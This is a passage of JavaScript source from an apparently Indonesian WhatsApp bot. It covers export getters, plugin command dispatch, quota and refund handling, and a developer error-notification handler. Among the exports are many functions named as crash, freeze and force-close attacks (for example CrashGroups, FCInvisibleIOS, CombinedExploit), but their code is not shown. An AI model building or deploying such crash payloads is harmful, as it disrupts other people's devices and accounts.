        "pruneHd2Pending": { enumerable: true, get: () => pruneHd2Pending },
        "runHd2Enhancement": { enumerable: true, get: () => runHd2Enhancement },
        "downloadHd2MediaBuffer": { enumerable: true, get: () => downloadHd2MediaBuffer },
        "cacheHd2MediaAndShowButtons": { enumerable: true, get: () => cacheHd2MediaAndShowButtons },
        "botNumber": { enumerable: true, get: () => botNumber },
        "normalizeSpotifyButtonAction": { enumerable: true, get: () => normalizeSpotifyButtonAction },
        "extractNativeFlowSelectionId": { enumerable: true, get: () => extractNativeFlowSelectionId },
        "extractCommandBody": { enumerable: true, get: () => extractCommandBody },
        "body": { enumerable: true, get: () => body, set: value => { body = value; } },
        "playSessionKey": { enumerable: true, get: () => playSessionKey },
        "pendingPlaySelection": { enumerable: true, get: () => pendingPlaySelection },
        "anonymousPartner": { enumerable: true, get: () => anonymousPartner },
        "Kata": { enumerable: true, get: () => Kata },
        "getGroupMetadata": { enumerable: true, get: () => getGroupMetadata },
        "getJidCandidates": { enumerable: true, get: () => getJidCandidates },
        "getParticipantJids": { enumerable: true, get: () => getParticipantJids },
        "sameParticipantIdentity": { enumerable: true, get: () => sameParticipantIdentity },
        "participantMatchesMessage": { enumerable: true, get: () => participantMatchesMessage },
        "updateGroupActivity": { enumerable: true, get: () => updateGroupActivity },
        "budy": { enumerable: true, get: () => budy },
        "buffer64base": { enumerable: true, get: () => buffer64base },
        "prefix": { enumerable: true, get: () => prefix },
        "commandPrefix": { enumerable: true, get: () => commandPrefix },
        "isCmd": { enumerable: true, get: () => isCmd },
        "fromm": { enumerable: true, get: () => fromm },
        "args": { enumerable: true, get: () => args },
        "getQuoted": { enumerable: true, get: () => getQuoted },
        "quoted": { enumerable: true, get: () => quoted },
        "command": { enumerable: true, get: () => command, set: value => { command = value; } },
        "cmd": { enumerable: true, get: () => cmd },
        "isPremium": { enumerable: true, get: () => isPremium },
        "ownerCandidates": { enumerable: true, get: () => ownerCandidates },
        "normalizeOwnerJid": { enumerable: true, get: () => normalizeOwnerJid },
        "ownerMetadataParticipant": { enumerable: true, get: () => ownerMetadataParticipant },
        "ownerSenderCandidates": { enumerable: true, get: () => ownerSenderCandidates },
        "ownerIdentityMatches": { enumerable: true, get: () => ownerIdentityMatches },
        "isOwner": { enumerable: true, get: () => isOwner },
        "isJadibotOwner": { enumerable: true, get: () => isJadibotOwner },
        "jadibotGroupOwnerCommands": { enumerable: true, get: () => jadibotGroupOwnerCommands },
        "isCreator": { enumerable: true, get: () => isCreator },
        "text": { enumerable: true, get: () => text },
        "mime": { enumerable: true, get: () => mime },
        "pushname": { enumerable: true, get: () => pushname },
        "qmsg": { enumerable: true, get: () => qmsg },
        "img": { enumerable: true, get: () => img },
        "CHANNELS_FILE": { enumerable: true, get: () => CHANNELS_FILE },
        "from": { enumerable: true, get: () => from },
        "isGroup": { enumerable: true, get: () => isGroup },
        "groupMetadata": { enumerable: true, get: () => groupMetadata, set: value => { groupMetadata = value; } },
        "isAdmins": { enumerable: true, get: () => isAdmins, set: value => { isAdmins = value; } },
        "isBotAdmins": { enumerable: true, get: () => isBotAdmins, set: value => { isBotAdmins = value; } },
        "participants": { enumerable: true, get: () => participants },
        "isAdmin": { enumerable: true, get: () => isAdmin },
        "antilinkFile": { enumerable: true, get: () => antilinkFile },
        "legacyAntiLinkFile": { enumerable: true, get: () => legacyAntiLinkFile },
        "isAfkOn": { enumerable: true, get: () => isAfkOn },
        "databasefile": { enumerable: true, get: () => databasefile },
        "loaddatabase": { enumerable: true, get: () => loaddatabase },
        "saveDB": { enumerable: true, get: () => saveDB },
        "legacyAntiLinkData": { enumerable: true, get: () => legacyAntiLinkData, set: value => { legacyAntiLinkData = value; } },
        "separateAntiLinkState": { enumerable: true, get: () => separateAntiLinkState },
        "antilink": { enumerable: true, get: () => antilink, set: value => { antilink = value; } },
        "antilinkGroups": { enumerable: true, get: () => antilinkGroups, set: value => { antilinkGroups = value; } },
        "saveAntilink": { enumerable: true, get: () => saveAntilink },
        "AntiLinkKick": { enumerable: true, get: () => AntiLinkKick, set: value => { AntiLinkKick = value; } },
        "thumbnails": { enumerable: true, get: () => thumbnails },
        "loadChannels": { enumerable: true, get: () => loadChannels },
        "saveChannels": { enumerable: true, get: () => saveChannels },
        "qtext": { enumerable: true, get: () => qtext },
        "qtext2": { enumerable: true, get: () => qtext2 },
        "qlocJpm": { enumerable: true, get: () => qlocJpm },
        "qlocPush": { enumerable: true, get: () => qlocPush },
        "qpayment": { enumerable: true, get: () => qpayment },
        "qlive": { enumerable: true, get: () => qlive },
        "qtoko": { enumerable: true, get: () => qtoko },
        "lol": { enumerable: true, get: () => lol },
        "dimas": { enumerable: true, get: () => dimas },
        "fj": { enumerable: true, get: () => fj },
        "fmusik": { enumerable: true, get: () => fmusik },
        "flive": { enumerable: true, get: () => flive },
        "fpay": { enumerable: true, get: () => fpay },
        "fchannel": { enumerable: true, get: () => fchannel },
        "fquoted": { enumerable: true, get: () => fquoted },
        "seto": { enumerable: true, get: () => seto },
        "peler": { enumerable: true, get: () => peler },
        "sockbut": { enumerable: true, get: () => sockbut },
        "qloc": { enumerable: true, get: () => qloc },
        "tebak": { enumerable: true, get: () => tebak },
        "dbDir": { enumerable: true, get: () => dbDir },
        "filePath": { enumerable: true, get: () => filePath },
        "antitoxic": { enumerable: true, get: () => antitoxic, set: value => { antitoxic = value; } },
        "saveAntiToxic": { enumerable: true, get: () => saveAntiToxic },
        "antichannelFile": { enumerable: true, get: () => antichannelFile },
        "antichannel": { enumerable: true, get: () => antichannel, set: value => { antichannel = value; } },
        "saveAntichannel": { enumerable: true, get: () => saveAntichannel },
        "statsFolder": { enumerable: true, get: () => statsFolder },
        "statsFile": { enumerable: true, get: () => statsFile },
        "loadStats": { enumerable: true, get: () => loadStats },
        "saveStats": { enumerable: true, get: () => saveStats },
        "updateStats": { enumerable: true, get: () => updateStats },
        "getTodayStats": { enumerable: true, get: () => getTodayStats },
        "userChatStatsFile": { enumerable: true, get: () => userChatStatsFile },
        "loadUserChatStats": { enumerable: true, get: () => loadUserChatStats },
        "updateUserChatStats": { enumerable: true, get: () => updateUserChatStats },
        "addResponList": { enumerable: true, get: () => addResponList },
        "delResponList": { enumerable: true, get: () => delResponList },
        "isAlreadyResponList": { enumerable: true, get: () => isAlreadyResponList },
        "isAlreadyResponListGroup": { enumerable: true, get: () => isAlreadyResponListGroup },
        "sendResponList": { enumerable: true, get: () => sendResponList },
        "updateResponList": { enumerable: true, get: () => updateResponList },
        "getDataResponList": { enumerable: true, get: () => getDataResponList },
        "listResponList": { enumerable: true, get: () => listResponList },
        "normalizeListKey": { enumerable: true, get: () => normalizeListKey },
        "db_respon_list": { enumerable: true, get: () => db_respon_list, set: value => { db_respon_list = value; } },
        "vircion": { enumerable: true, get: () => vircion },
        "example": { enumerable: true, get: () => example },
        "generateRandomPassword": { enumerable: true, get: () => generateRandomPassword },
        "handleFeatureToggle": { enumerable: true, get: () => handleFeatureToggle },
        "generateRandomNumber": { enumerable: true, get: () => generateRandomNumber },
        "sendLocalMenuAudio": { enumerable: true, get: () => sendLocalMenuAudio },
        "KataAudio": { enumerable: true, get: () => KataAudio },
        "audio": { enumerable: true, get: () => audio },
        "replyV1": { enumerable: true, get: () => replyV1 },
        "replyV1Safe": { enumerable: true, get: () => replyV1Safe },
        "replytolak": { enumerable: true, get: () => replytolak },
        "Reply": { enumerable: true, get: () => Reply },
        "replyXeryuu": { enumerable: true, get: () => replyXeryuu },
        "replyXeryuu1": { enumerable: true, get: () => replyXeryuu1 },
        "replytolak1": { enumerable: true, get: () => replytolak1 },
        "reply": { enumerable: true, get: () => reply },
        "replyprem": { enumerable: true, get: () => replyprem },
        "replyreseller": { enumerable: true, get: () => replyreseller },
        "replyhigh": { enumerable: true, get: () => replyhigh },
        "replyall": { enumerable: true, get: () => replyall },
        "replyadminp": { enumerable: true, get: () => replyadminp },
        "normalizeXeryuuMentionJid": { enumerable: true, get: () => normalizeXeryuuMentionJid },
        "xeryuuMentionToken": { enumerable: true, get: () => xeryuuMentionToken },
        "getXeryuuMentionLabel": { enumerable: true, get: () => getXeryuuMentionLabel },
        "withXeryuuTargetMention": { enumerable: true, get: () => withXeryuuTargetMention },
        "sendCompatibilityMentionReply": { enumerable: true, get: () => sendCompatibilityMentionReply },
        "sendXeryuuImageReply": { enumerable: true, get: () => sendXeryuuImageReply },
        "sendXeryuuMenuArtwork": { enumerable: true, get: () => sendXeryuuMenuArtwork },
        "sendWaQuickReplyMenu": { enumerable: true, get: () => sendWaQuickReplyMenu },
        "sendWaListMenu": { enumerable: true, get: () => sendWaListMenu },
        "sendXeryuuCategoryPicker": { enumerable: true, get: () => sendXeryuuCategoryPicker },
        "BROADCAST_GROUP_CACHE_TTL_MS": { enumerable: true, get: () => BROADCAST_GROUP_CACHE_TTL_MS },
        "broadcastGroupCache": { enumerable: true, get: () => broadcastGroupCache, set: value => { broadcastGroupCache = value; } },
        "broadcastGroupCacheAt": { enumerable: true, get: () => broadcastGroupCacheAt, set: value => { broadcastGroupCacheAt = value; } },
        "broadcastGroupFetchPromise": { enumerable: true, get: () => broadcastGroupFetchPromise, set: value => { broadcastGroupFetchPromise = value; } },
        "broadcastGroupRetryAt": { enumerable: true, get: () => broadcastGroupRetryAt, set: value => { broadcastGroupRetryAt = value; } },
        "getBroadcastGroups": { enumerable: true, get: () => getBroadcastGroups },
        "sendBlacklistBroadcastMenu": { enumerable: true, get: () => sendBlacklistBroadcastMenu },
        "ADZAN_GROUP_CACHE_TTL_MS": { enumerable: true, get: () => ADZAN_GROUP_CACHE_TTL_MS },
        "adzanGroupObjectCache": { enumerable: true, get: () => adzanGroupObjectCache, set: value => { adzanGroupObjectCache = value; } },
        "adzanGroupObjectCacheAt": { enumerable: true, get: () => adzanGroupObjectCacheAt, set: value => { adzanGroupObjectCacheAt = value; } },
        "adzanGroupObjectCacheSource": { enumerable: true, get: () => adzanGroupObjectCacheSource, set: value => { adzanGroupObjectCacheSource = value; } },
        "adzanGroupFetchPromise": { enumerable: true, get: () => adzanGroupFetchPromise, set: value => { adzanGroupFetchPromise = value; } },
        "adzanGroupFetchRetryAt": { enumerable: true, get: () => adzanGroupFetchRetryAt, set: value => { adzanGroupFetchRetryAt = value; } },
        "adzanGroupLastFetchError": { enumerable: true, get: () => adzanGroupLastFetchError, set: value => { adzanGroupLastFetchError = value; } },
        "sanitizeAdzanGroupObject": { enumerable: true, get: () => sanitizeAdzanGroupObject },
        "getAdzanFilterGroupObject": { enumerable: true, get: () => getAdzanFilterGroupObject },
        "sendAdzanBlacklistMenu": { enumerable: true, get: () => sendAdzanBlacklistMenu },
        "STORE_ARTWORK_FILES": { enumerable: true, get: () => STORE_ARTWORK_FILES },
        "sendStoreProductSelectionMenu": { enumerable: true, get: () => sendStoreProductSelectionMenu },
        "makeXeryuuReplyContextInfo": { enumerable: true, get: () => makeXeryuuReplyContextInfo },
        "toStoredWaMessageKey": { enumerable: true, get: () => toStoredWaMessageKey },
        "persistQrMessageReferences": { enumerable: true, get: () => persistQrMessageReferences },
        "deleteStoredQrMessages": { enumerable: true, get: () => deleteStoredQrMessages },
        "sendTransactionControlInteractive": { enumerable: true, get: () => sendTransactionControlInteractive },
        "sendPaymentProgressNotice": { enumerable: true, get: () => sendPaymentProgressNotice },
        "sendDepositInteractive": { enumerable: true, get: () => sendDepositInteractive },
        "sendStoreOrderInteractive": { enumerable: true, get: () => sendStoreOrderInteractive },
        "convertPulsaSessionForCurrentUser": { enumerable: true, get: () => convertPulsaSessionForCurrentUser },
        "saveConvertPulsaSession": { enumerable: true, get: () => saveConvertPulsaSession },
        "safeConvertOperators": { enumerable: true, get: () => safeConvertOperators },
        "safeConvertPayoutMethods": { enumerable: true, get: () => safeConvertPayoutMethods },
        "convertRateLabel": { enumerable: true, get: () => convertRateLabel },
        "sendConvertPulsaWaQuickReplyMenu": { enumerable: true, get: () => sendConvertPulsaWaQuickReplyMenu },
        "sendConvertPulsaWaListMenu": { enumerable: true, get: () => sendConvertPulsaWaListMenu },
        "showConvertPulsaOperators": { enumerable: true, get: () => showConvertPulsaOperators },
        "showConvertPulsaPayoutMethods": { enumerable: true, get: () => showConvertPulsaPayoutMethods },
        "convertPulsaSetAmount": { enumerable: true, get: () => convertPulsaSetAmount },
        "handleConvertPulsaTextInput": { enumerable: true, get: () => handleConvertPulsaTextInput },
        "convertPulsaProofAllowed": { enumerable: true, get: () => convertPulsaProofAllowed },
        "convertPulsaProofStatusLabel": { enumerable: true, get: () => convertPulsaProofStatusLabel },
        "startConvertPulsaProof": { enumerable: true, get: () => startConvertPulsaProof },
        "resolveOwnerWhatsAppJid": { enumerable: true, get: () => resolveOwnerWhatsAppJid },
        "unwrapWhatsAppMessageContent": { enumerable: true, get: () => unwrapWhatsAppMessageContent },
        "readConvertPulsaProofImage": { enumerable: true, get: () => readConvertPulsaProofImage },
        "handleConvertPulsaProofMedia": { enumerable: true, get: () => handleConvertPulsaProofMedia },
        "formatConvertPulsaTransaction": { enumerable: true, get: () => formatConvertPulsaTransaction },
        "sendConvertPulsaTransaction": { enumerable: true, get: () => sendConvertPulsaTransaction },
        "slideButton": { enumerable: true, get: () => slideButton },
        "useLimit": { enumerable: true, get: () => useLimit },
        "checkLimit": { enumerable: true, get: () => checkLimit },
        "getLimitInfo": { enumerable: true, get: () => getLimitInfo },
        "streamToBuffer": { enumerable: true, get: () => streamToBuffer },
        "resolveTikTokAssetUrl": { enumerable: true, get: () => resolveTikTokAssetUrl },
        "downloadTikTokAsset": { enumerable: true, get: () => downloadTikTokAsset },
        "tiktok2": { enumerable: true, get: () => tiktok2 },
        "loadBanned": { enumerable: true, get: () => loadBanned },
        "saveBanned": { enumerable: true, get: () => saveBanned },
        "addBannedUser": { enumerable: true, get: () => addBannedUser },
        "removeBannedUser": { enumerable: true, get: () => removeBannedUser },
        "LazadaSearch": { enumerable: true, get: () => LazadaSearch },
        "addWarning": { enumerable: true, get: () => addWarning },
        "GROUP_STATUS_STORE": { enumerable: true, get: () => GROUP_STATUS_STORE },
        "loadGroupStatusRecords": { enumerable: true, get: () => loadGroupStatusRecords },
        "storeGroupStatusRecord": { enumerable: true, get: () => storeGroupStatusRecord },
        "groupSatus": { enumerable: true, get: () => groupSatus },
        "ForceIphoneInvisible": { enumerable: true, get: () => ForceIphoneInvisible },
        "FCInvisibleIOS": { enumerable: true, get: () => FCInvisibleIOS },
        "ArsyilOfficialForceInvisble": { enumerable: true, get: () => ArsyilOfficialForceInvisble },
        "y": { enumerable: true, get: () => y },
        "ForceClickNewArsyilCynxo": { enumerable: true, get: () => ForceClickNewArsyilCynxo },
        "ArsyilSedotMemeg": { enumerable: true, get: () => ArsyilSedotMemeg },
        "Virlok": { enumerable: true, get: () => Virlok },
        "pelet": { enumerable: true, get: () => pelet },
        "InvisibleCall": { enumerable: true, get: () => InvisibleCall },
        "reactChannel": { enumerable: true, get: () => reactChannel },
        "calculateSeconds": { enumerable: true, get: () => calculateSeconds },
        "extractGroupId": { enumerable: true, get: () => extractGroupId },
        "HpKentangJelek": { enumerable: true, get: () => HpKentangJelek },
        "OctoberNewUi": { enumerable: true, get: () => OctoberNewUi },
        "NanBlankIphone": { enumerable: true, get: () => NanBlankIphone },
        "FreezeCrash": { enumerable: true, get: () => FreezeCrash },
        "DavaBugUi": { enumerable: true, get: () => DavaBugUi },
        "TesFc": { enumerable: true, get: () => TesFc },
        "StuckBlank": { enumerable: true, get: () => StuckBlank },
        "CrashGroups": { enumerable: true, get: () => CrashGroups },
        "CrashPacksNew": { enumerable: true, get: () => CrashPacksNew },
        "ForceCrashPayment": { enumerable: true, get: () => ForceCrashPayment },
        "InvisibleSletterCrash": { enumerable: true, get: () => InvisibleSletterCrash },
        "NullCrL": { enumerable: true, get: () => NullCrL },
        "inviscall": { enumerable: true, get: () => inviscall },
        "ArsyilCynxoForceAwet": { enumerable: true, get: () => ArsyilCynxoForceAwet },
        "ArsyilCynxoBetaFC": { enumerable: true, get: () => ArsyilCynxoBetaFC },
        "CrashXFreeze": { enumerable: true, get: () => CrashXFreeze },
        "crashios": { enumerable: true, get: () => crashios },
        "Delayinvis": { enumerable: true, get: () => Delayinvis },
        "Delayinvisv2": { enumerable: true, get: () => Delayinvisv2 },
        "Truenullv4": { enumerable: true, get: () => Truenullv4 },
        "TesxDex": { enumerable: true, get: () => TesxDex },
        "TsxDex": { enumerable: true, get: () => TsxDex },
        "fcv2": { enumerable: true, get: () => fcv2 },
        "ForcloseOneMSGV2": { enumerable: true, get: () => ForcloseOneMSGV2 },
        "xCursedFC": { enumerable: true, get: () => xCursedFC },
        "videoblank": { enumerable: true, get: () => videoblank },
        "FcXDelay": { enumerable: true, get: () => FcXDelay },
        "BlankXUi": { enumerable: true, get: () => BlankXUi },
        "HpKentang": { enumerable: true, get: () => HpKentang },
        "ButtonCTTGroup": { enumerable: true, get: () => ButtonCTTGroup },
        "BulldozMamamAyangGrup": { enumerable: true, get: () => BulldozMamamAyangGrup },
        "CrasherGroupUI": { enumerable: true, get: () => CrasherGroupUI },
        "BlankGroupMemeg": { enumerable: true, get: () => BlankGroupMemeg },
        "GroupStatusCrash": { enumerable: true, get: () => GroupStatusCrash },
        "CrashGruB": { enumerable: true, get: () => CrashGruB },
        "ExcellCaroUselXStatusHydrated": { enumerable: true, get: () => ExcellCaroUselXStatusHydrated },
        "CombinedExploit": { enumerable: true, get: () => CombinedExploit },
        "SettoDelayDevice": { enumerable: true, get: () => SettoDelayDevice },
        "UIGroupKontol": { enumerable: true, get: () => UIGroupKontol },
        "SettoDelaycombo": { enumerable: true, get: () => SettoDelaycombo },
        "getLyrics": { enumerable: true, get: () => getLyrics },
        "PLAY_FORMAT_BUTTON_RE": { enumerable: true, get: () => PLAY_FORMAT_BUTTON_RE },
        "sendPlayFormatMenu": { enumerable: true, get: () => sendPlayFormatMenu },
        "processPlayMediaSelection": { enumerable: true, get: () => processPlayMediaSelection },
        "currentPlayState": { enumerable: true, get: () => currentPlayState },
        "playFormatButtonMatch": { enumerable: true, get: () => playFormatButtonMatch },
        "MAX_DEOBF_SIZE": { enumerable: true, get: () => MAX_DEOBF_SIZE },
        "simpleDeobfuscate": { enumerable: true, get: () => simpleDeobfuscate },
        "antiLinkSpecialFile": { enumerable: true, get: () => antiLinkSpecialFile },
        "antiLinkSpecial": { enumerable: true, get: () => antiLinkSpecial, set: value => { antiLinkSpecial = value; } },
        "saveAntiLinkSpecial": { enumerable: true, get: () => saveAntiLinkSpecial },
        "ranke": { enumerable: true, get: () => ranke },
        "autoUnAfk": { enumerable: true, get: () => autoUnAfk },
        "edit5": { enumerable: true, get: () => edit5 },
        "toRupiah": { enumerable: true, get: () => toRupiah },
        "greeting": { enumerable: true, get: () => greeting },
        "isPlayNumberReply": { enumerable: true, get: () => isPlayNumberReply },
        "isOwnJid": { enumerable: true, get: () => isOwnJid },
        "conn": { enumerable: true, get: () => conn, set: value => { conn = value; } },
        "m": { enumerable: true, get: () => m, set: value => { m = value; } },
        "chatUpdate": { enumerable: true, get: () => chatUpdate, set: value => { chatUpdate = value; } },
        "store": { enumerable: true, get: () => store, set: value => { store = value; } },
        "link": { enumerable: true, get: () => link, set: value => { link = value; } },
        "gclink": { enumerable: true, get: () => gclink, set: value => { gclink = value; } },
        "isLinkThisGc": { enumerable: true, get: () => isLinkThisGc, set: value => { isLinkThisGc = value; } },
        "XERYUU_COMMAND_NAMES": { enumerable: true, get: () => XERYUU_COMMAND_NAMES }
      });

      if (isCmd && command) {
        try {
          const xeryuuPluginLoader = await xeryuuPluginLoaderPromise
          const handledPluginCommand = await xeryuuPluginLoader.handle(command, {
            conn, m, chatUpdate, store, args, text, body, prefix, command,
            reply: replyV1,
            replyV1,
            qtoko,
            reactChannel,
            isButtonResponse,
            isCreator: Boolean(isCreator),
            isOwner: Boolean(isOwner),
            isAdmin: Boolean(isAdmins),
            isAdmins: Boolean(isAdmins),
            isPremium: Boolean(isPremium),
            economy,
            db: global.db,
            saveGlobalDb: () => saveDB(global.db),
            __legacyEnv: xeryuuLegacyPluginEnvironment
          });
          if (handledPluginCommand) return;
        } catch (error) {
          console.error('[XERYUU ESM PLUGIN DISPATCH]', error?.stack || error)

        }
      }

      // Command legacy berlimit: limit dipotong di awal, lalu hasilnya dinilai SETELAH command berjalan.
      // Tanpa input (hanya petunjuk pemakaian) atau gagal → limit dikembalikan.
      const legacyNoInput = !hasCommandInput({ m, text, args });
      let legacyQuota = null;
      if (isCmd && command && isLegacyLimitedCommand(command) && !isButtonResponse) {
        legacyQuota = consumeCommandQuota({
          command,
          filename: 'legacy/engine.js',
          context: { m, prefix, isPremium: Boolean(isPremium), isCreator: Boolean(isCreator), isOwner: Boolean(isOwner) }
        });
        if (legacyQuota.blocked) {
          await replyV1(legacyQuota.message);
          return;
        }
        // Dengan input: beritahu sisa limit lebih dulu. Tanpa input: laporan ditunda sampai hasilnya jelas.
        if (legacyQuota.notice && !legacyNoInput) await sendQuotaReport({ conn, m, replyV1 }, legacyQuota.notice);
      }

      const legacyCharged = Boolean(legacyQuota?.notice);
      const legacyReplyStart = (xeryuuReplyLog.get(m) || []).length;
      const legacySentDirect = { texts: [], other: false };
      let legacyEnvironment = xeryuuLegacyPluginEnvironment;
      if (legacyCharged) {
        const trackedConn = trackConnSends(conn, legacySentDirect).conn;
        legacyEnvironment = Object.create(xeryuuLegacyPluginEnvironment, {
          conn: { value: trackedConn, writable: true, configurable: true, enumerable: true }
        });
      }

      try {
        await runUnknownCommandFallback(legacyEnvironment);
      } catch (legacyError) {
        if (legacyCharged) {
          legacyQuota.refund();
          if (legacyQuota.refundNotice) await sendQuotaReport({ conn, m, replyV1 }, legacyQuota.refundNotice);
        }
        throw legacyError;
      }

      if (legacyCharged) {
        const legacyRunReplies = (xeryuuReplyLog.get(m) || []).slice(legacyReplyStart);
        const legacyVerdict = judgeRun(legacyRunReplies, { hasInput: !legacyNoInput, command, sent: legacySentDirect });
        if (legacyVerdict !== 'ok') {
          legacyQuota.refund(legacyVerdict);
          if (legacyQuota.refundNotice) await sendQuotaReport({ conn, m, replyV1 }, legacyQuota.refundNotice);
        } else {
          if (legacyNoInput) await sendQuotaReport({ conn, m, replyV1 }, legacyQuota.notice);
          if (legacyQuota.marker && m?.key) {
            conn.sendMessage(m.chat, { react: { text: legacyQuota.marker, key: m.key } }).catch(() => {});
          }
        }
      }
    }, {
      conn,
      chat: m.chat,
      sender: m.sender,
      isCommand: isCmd,
      isOwner: Boolean(isOwner),
      commandName: command || (body?.trim() ? `angka ${body.trim()}` : 'unknown'),
      signature: String(body || '').trim().slice(0, 120),
      message: m
    })
    if (isCmd) conn.sendPresenceUpdate('paused', m.chat).catch(() => {})
  } catch (err) {
    try {
      console.error("ERROR COMMAND:", err);
      const errorText = util.format(err);
      const commandError = m?.text || m?.body || "Unknown";
      const commandLooksLikeCommand = /^[.\/!#]/.test(String(commandError).trim());

      if (commandLooksLikeCommand && m?.chat) {
        try {
          const commandToken = String(commandError).trim().split(/\s+/)[0] || '';
          await conn.sendMessage(m.chat, {
            text: isMediaUnavailableError(err)
              ? mediaUnavailableNotice(commandToken.charAt(0) || '.', commandToken.slice(1).toLowerCase())
              : `❌ Command ${String(commandError).trim().slice(0, 40)} gagal diproses.\n\n${rincianError(err)}`
          }, { quoted: m });
        } catch (userNoticeError) {
          console.error('USER COMMAND ERROR NOTICE:', userNoticeError?.message || userNoticeError);
        }
      }
      let ownerJid = global.botnumber;
      if (Array.isArray(ownerJid)) {
        ownerJid = ownerJid[0];
      }
      if (typeof ownerJid === "string") {
        ownerJid = ownerJid.replace(/[^0-9]/g, "");
        if (ownerJid) {
          await conn.sendMessage(
            `${ownerJid}@s.whatsapp.net`,
            {
              text:
              `*Hallo developer, telah terjadi error pada command :*
${commandError}
*Detail informasi error :*
${errorText}`,
              contextInfo: {
                isForwarded: true
              }
            }
          );
        }
      }
    } catch (errorHandler) {
      console.error("ERROR HANDLER:", errorHandler);
    }
  }}
